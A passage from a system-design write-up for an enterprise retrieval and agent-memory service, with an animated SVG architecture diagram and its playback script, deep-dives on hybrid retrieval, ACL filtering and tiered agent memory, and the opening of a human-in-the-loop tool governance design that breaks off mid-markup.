        <text class="dd-txt-soft" x="530" y="1889" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">ASYNC POST-SESS…</text>
        <g data-motion-item data-step="1" aria-label="Stage 1: Enterprise Connectors (Docs, PDFs, Slack, Git), Kafka Ingestion Stream,">
          <rect class="dd-mask" x="368" y="76" width="212" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-external" x="368" y="76" width="212" height="68" rx="6" fill="rgba(45,49,66,0.03)" stroke="rgba(45,49,66,0.30)" stroke-width="1"/>
          <rect class="dd-tag-soft" x="376" y="82" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.25)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="390" y="91" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">EXT</text>
          <text class="dd-txt-ink" x="474" y="114" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Enterprise Connectors</text>
          <text class="dd-txt-ink" x="474" y="129" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">(Docs, PDFs, Slack, Git)</text>
          <rect class="dd-mask" x="488" y="280" width="196" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="488" y="280" width="196" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="496" y="286" width="36" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="514" y="295" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">QUEUE</text>
          <text class="dd-txt-ink" x="586" y="323" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Kafka Ingestion Stream</text>
          <rect class="dd-mask" x="632" y="76" width="204" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-external" x="632" y="76" width="204" height="68" rx="6" fill="rgba(45,49,66,0.03)" stroke="rgba(45,49,66,0.30)" stroke-width="1"/>
          <rect class="dd-tag-soft" x="640" y="82" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.25)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="654" y="91" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">EXT</text>
          <text class="dd-txt-ink" x="734" y="114" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">IdP / Permission Change</text>
          <text class="dd-txt-ink" x="734" y="129" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Webhook</text>
          <rect class="dd-mask" x="104" y="76" width="212" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-input" x="104" y="76" width="212" height="68" rx="6" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
          <rect class="dd-tag-soft" x="112" y="82" width="28" height="12" rx="2" fill="transparent" stroke="rgba(90,101,128,0.40)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="126" y="91" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="210" y="114" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Agent Retrieval / Memory</text>
          <text class="dd-txt-ink" x="210" y="129" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Request</text>
          <rect class="dd-mask" x="256" y="280" width="180" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-focal" x="256" y="280" width="180" height="68" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
          <rect class="dd-tag-focal" x="264" y="286" width="32" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="280" y="295" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">CORE</text>
          <text class="dd-txt-ink" x="346" y="318" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Retrieval and Memory</text>
          <text class="dd-txt-ink" x="346" y="333" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Service</text>
          <text class="dd-wm-accent" x="428" y="342" fill="rgba(191,69,32,0.08)" font-size="28" font-weight="600" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="end">01</text>
        </g>
        <g data-motion-item data-step="2" aria-label="Stage 2: VLM Layout Parser + Table Extractor, Redis Roaring Bitmap Principal Cac">
          <rect class="dd-mask" x="508" y="516" width="216" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="508" y="516" width="216" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="516" y="522" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="530" y="531" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="616" y="554" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">VLM Layout Parser + Table</text>
          <text class="dd-txt-ink" x="616" y="569" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Extractor</text>
          <rect class="dd-mask" x="224" y="516" width="232" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="224" y="516" width="232" height="68" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="232" y="522" width="36" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="250" y="531" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">CACHE</text>
          <text class="dd-txt-ink" x="340" y="554" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Redis Roaring Bitmap</text>
          <text class="dd-txt-ink" x="340" y="569" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Principal Cache (Sub-60s Sy…</text>
        </g>
        <g data-motion-item data-step="3" aria-label="Stage 3: Contextual Chunker (Haiku Summary Prefix), Dense Embedder + Sparse SPLA">
          <rect class="dd-mask" x="364" y="688" width="216" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="364" y="688" width="216" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="372" y="694" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="386" y="703" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="472" y="726" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Contextual Chunker (Haiku</text>
          <text class="dd-txt-ink" x="472" y="741" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Summary Prefix)</text>
          <rect class="dd-mask" x="368" y="860" width="204" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="368" y="860" width="204" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="376" y="866" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="390" y="875" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="470" y="898" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Dense Embedder + Sparse</text>
          <text class="dd-txt-ink" x="470" y="913" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">SPLADE/BM25 Tokenizer</text>
        </g>
        <g data-motion-item data-step="4" aria-label="Stage 4: Sharded Vector + BM25 Engine (Tenant-Routed)">
          <rect class="dd-mask" x="376" y="1048" width="196" height="100" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="376" y="1048" width="196" height="100" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="384" y="1054" width="36" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="402" y="1063" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">STORE</text>
          <text class="dd-txt-ink" x="474" y="1087" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Sharded Vector + BM25</text>
          <text class="dd-txt-ink" x="474" y="1102" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Engine (Tenant-Routed)</text>
          <text class="dd-txt-muted" x="474" y="1120" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">RAM Binary Index + NVMe FP16</text>
          <text class="dd-txt-muted" x="474" y="1133" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Rescore + ACL Filter</text>
        </g>
        <g data-motion-item data-step="5" aria-label="Stage 5: Reciprocal Rank Fusion (k=60) -&gt; Top 40">
          <rect class="dd-mask" x="376" y="1268" width="196" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="376" y="1268" width="196" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="384" y="1274" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="398" y="1283" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="474" y="1306" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Reciprocal Rank Fusion</text>
          <text class="dd-txt-ink" x="474" y="1321" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">(k=60) -&gt; Top 40</text>
        </g>
        <g data-motion-item data-step="6" aria-label="Stage 6: Cross-Encoder Reranker (GPU Micro-Batch) -&gt; Top 8, Citation Block Forma">
          <rect class="dd-mask" x="356" y="1440" width="232" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="356" y="1440" width="232" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="364" y="1446" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="378" y="1455" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="472" y="1478" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Cross-Encoder Reranker (GPU</text>
          <text class="dd-txt-ink" x="472" y="1493" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Micro-Batch) -&gt; Top 8</text>
          <rect class="dd-mask" x="368" y="1612" width="212" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="368" y="1612" width="212" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="376" y="1618" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="390" y="1627" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="474" y="1650" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Citation Block Formatter</text>
          <text class="dd-txt-ink" x="474" y="1665" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">(Source + Page Span)</text>
        </g>
        <g data-motion-item data-step="7" aria-label="Stage 7: Reasoning LLM + Background Memory Consolidator">
          <rect class="dd-mask" x="360" y="1784" width="224" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="360" y="1784" width="224" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="368" y="1790" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="382" y="1799" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="472" y="1822" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Reasoning LLM + Background</text>
          <text class="dd-txt-ink" x="472" y="1837" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Memory Consolidator</text>
        </g>
        <g data-motion-item data-step="8" aria-label="Stage 8: Agent Memory Store (PostgreSQL + pgvector)">
          <rect class="dd-mask" x="368" y="1988" width="204" height="100" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="368" y="1988" width="204" height="100" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="376" y="1994" width="28" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="390" y="2003" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="470" y="2027" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Agent Memory Store</text>
          <text class="dd-txt-ink" x="470" y="2042" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">(PostgreSQL + pgvector)</text>
          <text class="dd-txt-muted" x="470" y="2060" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Episodic Log + Consolidated</text>
          <text class="dd-txt-muted" x="470" y="2073" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Semantic Facts</text>
        </g>
        <line class="dd-rule" x1="40" y1="2120" x2="940" y2="2120" stroke="rgba(45,49,66,0.10)" stroke-width="0.8"/>
        <text class="dd-txt-muted" x="40" y="2136" fill="#4f5d75" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" letter-spacing="0.16em">LEGEND</text>
        <rect class="dd-box-external" x="40" y="2148" width="14" height="10" rx="2" fill="rgba(45,49,66,0.03)" stroke="rgba(45,49,66,0.30)" stroke-width="1"/>
        <text class="dd-txt-muted" x="60" y="2156" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">External / edge</text>
        <rect class="dd-box-backend" x="160" y="2148" width="14" height="10" rx="2" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
        <text class="dd-txt-muted" x="180" y="2156" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Service / step</text>
        <rect class="dd-box-input" x="275" y="2148" width="14" height="10" rx="2" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
        <text class="dd-txt-muted" x="295" y="2156" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Input / actor</text>
        <rect class="dd-box-focal" x="385" y="2148" width="14" height="10" rx="2" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
        <text class="dd-txt-muted" x="405" y="2156" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Focal / primary</text>
        <rect class="dd-box-store" x="505" y="2148" width="14" height="10" rx="2" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
        <text class="dd-txt-muted" x="525" y="2156" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Store / state</text>
      </svg>
    </div>
    <div data-motion-controls role="group" aria-label="Diagram playback controls">
      <button type="button" data-motion-action="prev">Previous</button>
      <button type="button" data-motion-action="play" aria-pressed="false">Play</button>
      <button type="button" data-motion-action="pause" aria-pressed="true">Pause</button>
      <button type="button" data-motion-action="next">Next</button>
      <button type="button" data-motion-action="replay">Replay</button>
      <span class="keyboard-help">←/→ step · Space play/pause · R replay</span>
      <span data-motion-status-visible aria-hidden="true">Step <span data-motion-step-label>8</span> of 8</span>
    </div>
    <p class="sr-only" data-motion-status role="status" aria-live="polite" aria-atomic="true"></p>
    <noscript><p>Animation controls require JavaScript. The complete final diagram is shown above.</p></noscript>
  </main>
  <script data-diagram-controls>
    (() => {
      const params = new URLSearchParams(location.search);
      const staticOverride = params.get('motion') === 'static' || document.documentElement.dataset.motion === 'static';
      const requestedStep = params.get('step');
      const reduce = matchMedia('(prefers-reduced-motion: reduce)');
      document.fonts.ready.then(() => { document.documentElement.dataset.fontsReady = 'true'; });

      document.querySelectorAll('[data-motion-root]').forEach((root) => {
        const count = Number(root.dataset.stepCount);
        const hold = parseFloat(getComputedStyle(root).getPropertyValue('--motion-hold')) || 720;
        const parsedStep = requestedStep !== null && /^\d+$/.test(requestedStep) ? Number(requestedStep) : null;
        const exactStep = params.get('motion') === 'step' && Number.isSafeInteger(parsedStep) && parsedStep >= 0 && parsedStep <= count ? parsedStep : null;
        const items = [...root.querySelectorAll('[data-motion-item]')];
        const labels = Array.from({ length: count + 1 }, (_, index) => index === 0
          ? 'Ready'
          : items.filter((item) => !item.hasAttribute('data-motion-decorative') && Number(item.dataset.step) === index)
              .map((item) => item.getAttribute('aria-label')).join('; '));
        const controls = root.querySelector('[data-motion-controls]');
        const status = root.querySelector('[data-motion-status]');
        const visibleStep = root.querySelector('[data-motion-step-label]');
        let step = count;
        let timer = 0;
        let playing = false;
        let stepBeforeReduce = 0;
        let resumeAfterReduce = root.dataset.motionMode === 'reveal';

        const buttons = (action) => controls.querySelector(`[data-motion-action="${action}"]`);
        const clearClock = () => { window.clearTimeout(timer); timer = 0; };
        const announce = () => { status.textContent = `Step ${step} of ${count}: ${labels[step] || 'Complete'}`; };
        const setControlsAvailable = (available) => {
          controls.hidden = !available;
          controls.setAttribute('aria-hidden', String(!available));
          controls.dataset.playbackDisabled = String(!available);
          controls.querySelectorAll('button').forEach((control) => { control.disabled = !available; });
        };

        function render(next, userInitiated = false) {
          step = Math.max(0, Math.min(count, next));
          root.dataset.stepCurrent = String(step);
          root.dataset.frame = step === count ? 'end' : step === 0 ? 'start' : 'step';
          items.forEach((item) => {
            const itemStep = Number(item.dataset.step);
            item.classList.toggle('is-visible', itemStep <= step);
            item.classList.toggle('is-current', itemStep === step);
          });
          if (visibleStep) visibleStep.textContent = String(step);
          const unavailable = controls.dataset.playbackDisabled === 'true';
          buttons('prev').disabled = unavailable || step === 0;
          buttons('next').disabled = unavailable || step === count;
          if (userInitiated) announce();
        }

        function pause(userInitiated = false) {
          clearClock();
          playing = false;
          root.classList.remove('is-playing');
          buttons('play').setAttribute('aria-pressed', 'false');
          buttons('pause').setAttribute('aria-pressed', 'true');
          if (userInitiated) status.textContent = `Paused at step ${step} of ${count}`;
        }

        function finish() {
          pause(false);
          root.dataset.frame = 'end';
          status.textContent = `Complete · step ${count} of ${count}`;
        }

        function tick() {
          if (!playing) return;
          if (step >= count) { finish(); return; }
          render(step + 1, false);
          if (step >= count) { finish(); return; }
          timer = window.setTimeout(tick, hold);
        }

        function play(fromStart = false, userInitiated = false) {
          clearClock();
          if (fromStart || step >= count) render(0, userInitiated);
          playing = true;
          root.classList.add('is-playing');
          buttons('play').setAttribute('aria-pressed', 'true');
          buttons('pause').setAttribute('aria-pressed', 'false');
          timer = window.setTimeout(tick, hold);
        }

        controls.addEventListener('click', (event) => {
          const button = event.target.closest('[data-motion-action]');
          if (!button) return;
          const action = button.dataset.motionAction;
          if (action === 'play') play(false, true);
          if (action === 'pause') pause(true);
          if (action === 'replay') play(true, true);
          if (action === 'prev') { pause(false); render(step - 1, true); }
          if (action === 'next') { pause(false); render(step + 1, true); }
        });

        root.addEventListener('keydown', (event) => {
          if (event.target.matches('input, textarea, select, a[href]')) return;
          const keys = { ArrowLeft: step - 1, ArrowRight: step + 1, Home: 0, End: count };
          if (event.code === 'Space' && !event.target.closest('button')) {
            event.preventDefault();
            playing ? pause(true) : play(false, true);
            return;
          }
          if (!event.ctrlKey && !event.metaKey && !event.altKey && event.key.toLowerCase() === 'r') {
            event.preventDefault();
            play(true, true);
            return;
          }
          if (!(event.key in keys)) return;
          event.preventDefault();
          pause(false);
          render(keys[event.key], true);
        });

        document.addEventListener('visibilitychange', () => {
          if (document.visibilityState === 'hidden' && playing) pause(false);
        });
        reduce.addEventListener('change', (event) => {
          if (event.matches && root.dataset.motionState !== 'reduced') {
            stepBeforeReduce = step;
            resumeAfterReduce = playing;
          }
          pause(false);
          if (event.matches) {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'reduced';
            status.textContent = 'Reduced motion · complete static frame · playback controls unavailable';
          } else if (staticOverride || root.dataset.motionMode === 'none') {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'static';
            status.textContent = 'Static frame · complete diagram · playback controls unavailable';
          } else {
            delete root.dataset.motionState;
            if (exactStep !== null) {
              setControlsAvailable(false);
              render(exactStep, false);
              root.dataset.frame = 'step';
              root.dataset.motionState = 'test';
              status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
            } else {
              setControlsAvailable(true);
              render(stepBeforeReduce, false);
              status.textContent = `Ready · step ${step} of ${count}`;
              if (resumeAfterReduce && root.dataset.motionMode === 'reveal') {
                play(false, false);
              }
            }
            resumeAfterReduce = false;
          }
        });

        if (staticOverride) {
          document.documentElement.dataset.motion = 'static';
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = 'static';
          status.textContent = 'Static frame · complete diagram · playback controls unavailable';
        } else if (reduce.matches || root.dataset.motionMode === 'none') {
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = reduce.matches ? 'reduced' : 'static';
          status.textContent = reduce.matches
            ? 'Reduced motion · complete static frame · playback controls unavailable'
            : 'Static frame · complete diagram · playback controls unavailable';
        } else if (exactStep !== null) {
          document.documentElement.dataset.motion = 'step';
          pause(false);
          setControlsAvailable(false);
          render(exactStep, false);
          root.dataset.frame = 'step';
          root.dataset.motionState = 'test';
          status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
        } else if (root.dataset.motionMode === 'reveal') {
          setControlsAvailable(true);
          render(0, false);
          play(false, false);
        } else {
          pause(false);
          setControlsAvailable(true);
          render(0, false);
          status.textContent = `Ready · step 0 of ${count}`;
        }
        root.classList.add('motion-ready');
      });
    })();
  </script>
</body>
</html>
```

### 4. Staff Deep-Dives

1. **Contextual Chunking + Hybrid RRF + Cross-Encoder Pipeline**:
   - Naive fixed-token splitting shreds financial tables and strips pronoun context (*"Revenue grew 18% in Q3"*—which company? which year?).
   - **Ingestion**: Parse PDF layout structurally (keeping Markdown tables intact), prepend a 50-token document-context header generated cheaply via `claude-haiku-5-5` batch API (`[Doc: Q3-2026 Supplier SLA | Section: Late Penalties]`), and index **both** dense embeddings (semantic synonyms) and **BM25 lexical postings** (exact SKU codes, error hexes like `ERR_BOM_4092`).
   - **Fusion**: Merge dense and lexical rankings deterministically using **Reciprocal Rank Fusion**:
     $$\text{Score}_{\text{RRF}}(d) = \frac{1}{60 + \text{rank}_{\text{dense}}(d)} + \frac{1}{60 + \text{rank}_{\text{bm25}}(d)}$$
     Pass the top 40 fused chunks through a lightweight `bge-reranker` / cross-encoder ($< 35\text{ ms}$ on TensorRT GPU batching) to select the top 8 high-precision blocks with `citations: {enabled: true}`.
2. **Pre-Filter ACL Security Trimming (Avoiding the Post-Filter Zero-Result Bug)**:
   - **Why Post-Filtering Fails**: If you fetch global top-50 vectors first and then filter by `user_has_access(doc)`, a user who only has permission to 0.1% of company docs gets **0 results** whenever the top-50 matches belong to executive folders.
   - **Solution**: Partition large enterprise tenants into dedicated physical shards; within a tenant shard, attach `allowed_group_ids` inverted metadata bitmaps to every chunk. Resolve the caller's transitive AD/Okta group list from Redis ($<1\text{ ms}$, updated via IdP webhooks within 60s) and execute **Filtered HNSW / DiskANN** traversal so graph hops *only* score authorized candidates, while ACL changes update document-level permission bitmaps without re-embedding chunks!
3. **Three-Tier Agent Memory Without Hallucination Drift**:
   - Agents that dump raw unverified summaries into a vector DB quickly suffer **memory poisoning** (an early mistaken assumption is retrieved as "fact" in future sessions).
   - Separate memory into three explicit tiers:
     - **Tier 1 (Working Context)**: Current session messages + dynamic compaction.
     - **Tier 2 (Immutable Episodic Log)**: Append-only timestamped transcript events (`session_id`, `turn_id`, `tool_outcomes`).
     - **Tier 3 (Consolidated Semantic & Procedural Memory)**: An asynchronous post-session worker extracts structured facts `(subject, predicate, object, valid_from, valid_until, source_turn_id, confidence)`. Contradictory updates **supersede** old facts via `valid_until = now()` rather than deleting history (bi-temporal modeling), and every injected memory carries its `source_turn_id` so the agent weights verified user preferences above inferred guesses.

### 5. Key Trade-Offs
| Decision | Chosen Approach | Rejected Alternative | Why It Wins at Staff Bar |
| :--- | :--- | :--- | :--- |
| **ACL Updates** | **Decoupled doc-ACL bitmap join / metadata update** | Embedding ACLs without indirection | Sharing a Google Drive folder with 5,000 employees updates 1 metadata row in $<1\text{ s}$ instead of re-embedding 50,000 chunks |
| **Vector Precision** | **RAM Binary Quantization + NVMe FP16 oversample rescore ($4\times$)** | Pure in-RAM FP32 HNSW | Cuts memory hardware bill by ~85% while recovering $>99\%$ recall@10 via $4\times$ oversampling rescore |
| **Memory Writes** | **Async background bi-temporal consolidation** | Synchronous `save_memory` tool on every chat turn | Keeps chat latency zero-overhead and prevents transient mid-conversation misunderstandings from polluting permanent memory |

---

## Design 4: Human-in-the-Loop (HITL) Governance & Safe Tool Execution Plane

### 1. Problem & SLOs
Design a centralized **Tool Execution & Governance Plane** used by dozens of internal enterprise agents to invoke 500+ tools (SQL databases, Stripe refunds, Kubernetes rollouts, ERP purchase orders, Slack notifications) with policy-as-code risk gates, durable human approvals, and zero duplicate side effects.
- **Scale**: $10,000\text{ tool invocations/sec}$ ($92\%$ low-risk read/auto-approved, $8\%$ mutating actions requiring risk scoring or human sign-off); up to $500,000$ concurrently paused workflows awaiting human response (SLA: 1 minute to 72 hours).
- **SLOs**: Policy evaluation overhead $< 10\text{ ms}$ ($p_{99}$); **0 compute threads/containers held idle** during human wait; cryptographic guarantee that approved parameters match executed parameters (**zero TOCTOU**); **exactly-once effective mutation** via end-to-end idempotency.

### 2. Capacity & State Storage Math
- **Policy Evaluation Throughput**: $10,000\text{ evals/sec}$ using compiled Cedar / OPA Rego policies cached in-process takes $\approx 0.15\text{ ms}$ CPU per evaluation -> trivial 4-pod fleet (`8 vCPU` each).
- **Suspended Checkpoint Footprint**: $500,000$ active paused runs $\times 40\text{ KB}$ compressed continuation snapshot = $20\text{ GB}$ hot state in PostgreSQL (easily fits in buffer cache of a single `db.r7g.2xlarge` primary + standby replica!). Compare that to holding $500,000$ Python worker processes open in RAM ($500,000 \times 50\text{ MB} = 25\text{ TB}$ RAM—impossible!).

### 3. Execution & Suspension Sequence

```html preview title="Execution & Suspension Sequence"
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Execution &amp; Suspension Sequence</title>
  <link href="https://fonts.googleapis.com/css2?family=Instrument+Serif:ital@0;1&family=Geist:wght@400;500;600&family=Geist+Mono:wght@400;500;600&family=Noto+Serif:ital@0;1&family=Noto+Sans+KR:wght@400;500;600&family=Noto+Serif+KR:wght@400&family=Noto+Sans+TC:wght@400;500;600&family=Noto+Serif+TC:wght@400&display=swap" rel="stylesheet">
  <style>
    *, *::before, *::after { box-sizing: border-box; }
    :root {
      color-scheme: light;
      --color-paper: #f5f5f5;
      --color-paper-2: #ececec;
      --color-card: #ffffff;
      --color-ink: #2d3142;
      --color-muted: #4f5d75;
      --color-soft: #5a6580;
      --color-rule: rgba(45,49,66,0.12);
      --color-rule-solid: #bfc0c0;
      --color-accent: #bf4520;
      --color-accent-tint: rgba(191,69,32,0.08);
      --color-link: #2e5aa8;
